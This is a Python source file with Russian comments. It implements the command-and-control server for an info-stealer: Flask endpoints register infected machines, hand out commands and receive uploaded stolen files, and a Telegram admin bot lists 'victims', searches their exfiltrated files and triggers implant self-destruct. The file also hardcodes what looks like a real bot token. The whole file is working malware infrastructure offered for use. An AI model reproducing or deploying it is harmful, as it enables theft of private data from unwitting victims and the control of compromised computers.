import os
import telebot
from flask import Flask, request, jsonify
import logging
from datetime import datetime
import threading

# --- ТВОЙ ТОКЕН ---
BOT_TOKEN = "9130449196:AAEUtBaEJv8rsomPS12gh58KdXUfHEH9qu8"
ADMIN_ID = 1733713541  # <--- ЗАМЕНИ НА СВОЙ ID (если не знаешь, оставь, но тогда напиши в логи)

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
app = Flask(__name__)
bot = telebot.TeleBot(BOT_TOKEN)

users_db = {}
files_db = {}

@app.route('/')
@app.route('/health')
def health():
    return "Bot is running"

# Твой API для стиллера
@app.route('/api/heartbeat', methods=['POST'])
def heartbeat():
    data = request.json
    user_id = str(data.get('user_id'))
    if user_id not in users_db:
        users_db[user_id] = {"name": data.get('name', 'Unknown'), "pc": data.get('pc', 'Unknown'), "files_count": 0, "commands": []}
        files_db[user_id] = []
    
    cmds = users_db[user_id].get("commands", [])
    users_db[user_id]["commands"] = []
    return jsonify({"status": "ok", "commands": cmds})

@app.route('/api/upload', methods=['POST'])
def upload():
    user_id = request.form.get('user_id')
    file_type = request.form.get('type', 'unknown')
    f = request.files.get('file')
    if f and user_id:
        filename = f"{user_id}_{datetime.now().timestamp()}_{f.filename}"
        f.save(filename)
        if user_id not in files_db: files_db[user_id] = []
        files_db[user_id].append({"name": filename, "type": file_type})
        users_db[user_id]["files_count"] += 1
        return "OK", 200
    return "Error", 400

# Команды
@bot.message_handler(commands=['start'])
def start(message):
    logging.info(f"!!! ПОЛУЧЕНО СООБЩЕНИЕ ОТ {message.from_user.id} !!!")
    if message.from_user.id != ADMIN_ID:
        bot.reply_to(message, f"⛔ Доступ запрещен. Твой ID: {message.from_user.id}. Вставь его в код ADMIN_ID.")
        return
    bot.reply_to(message, "🟢 [Ядро] :: Админ-панель активирована.\nДоступные команды:\n/infouser\n/sys\n/deletuser\n\nТакже можешь просто писать слова для поиска.")

@bot.message_handler(commands=['infouser'])
def info_user(message):
    if message.from_user.id != ADMIN_ID: return
    if not users_db: return bot.reply_to(message, "База пуста.")
    text = "📊 <b>Список жертв:</b>\n\n"
    for uid, info in users_db.items():
        text += f"🆔 <code>{uid}</code>\n👤 {info['name']}\n💻 {info['pc']}\n📁 Файлов: {info['files_count']}\n\n"
    bot.send_message(message.chat.id, text, parse_mode='HTML')

@bot.message_handler(commands=['sys'])
def sys_info(message):
    if message.from_user.id != ADMIN_ID: return
    args = message.text.split()
    if len(args) < 2: return bot.reply_to(message, "Использование: /sys [ID]")
    uid = args[1]
    if uid not in files_db or not files_db[uid]: return bot.reply_to(message, "Файлов нет.")
    text = f"📂 <b>Файлы {uid}:</b>\n\n" + "\n".join([f"▪️ [{f['type']}] {f['name']}" for f in files_db[uid]])
    bot.send_message(message.chat.id, text, parse_mode='HTML')

@bot.message_handler(commands=['deletuser'])
def delete_user(message):
    if message.from_user.id != ADMIN_ID: return
    args = message.text.split()
    if len(args) < 2: return bot.reply_to(message, "Использование: /deletuser [ID]")
    uid = args[1]
    if uid in users_db:
        users_db[uid]["commands"].append("self_destruct")
        files_db[uid] = []
        users_db[uid]["files_count"] = 0
        bot.reply_to(message, f"💀 Команда на удаление отправлена {uid}.")
    else: bot.reply_to(message, "Юзер не найден.")

@bot.message_handler(content_types=['text'])
def search(message):
    if message.from_user.id != ADMIN_ID: return
    query = message.text.lower()
    if query.startswith('/'): return
    results = []
    for uid, files in files_db.items():
        for f in files:
            if query in f['name'].lower() or query in f['type'].lower():
                results.append(f"Юзер {uid}: [{f['type']}] {f['name']}")
    if results:
        bot.reply_to(message, "🔍 <b>Результаты:</b>\n" + "\n".join(results[:20]), parse_mode='HTML')
    else:
        bot.reply_to(message, "Ничего не найдено.")

# ЗАПУСК БОТА БЕЗ ПОТОКОВ (Чтобы не было 409)
def start_bot():
    logging.info("ЗАПУСК БОТА...")
    bot.infinity_polling(skip_pending=True) # skip_pending решает конфликт

if __name__ == '__main__':
    # Запускаем бота в фоне
    threading.Thread(target=start_bot, daemon=True).start()
    
    # Запускаем Flask
    port = int(os.environ.get('PORT', 10000))
    app.run(host='0.0.0.0', port=port)
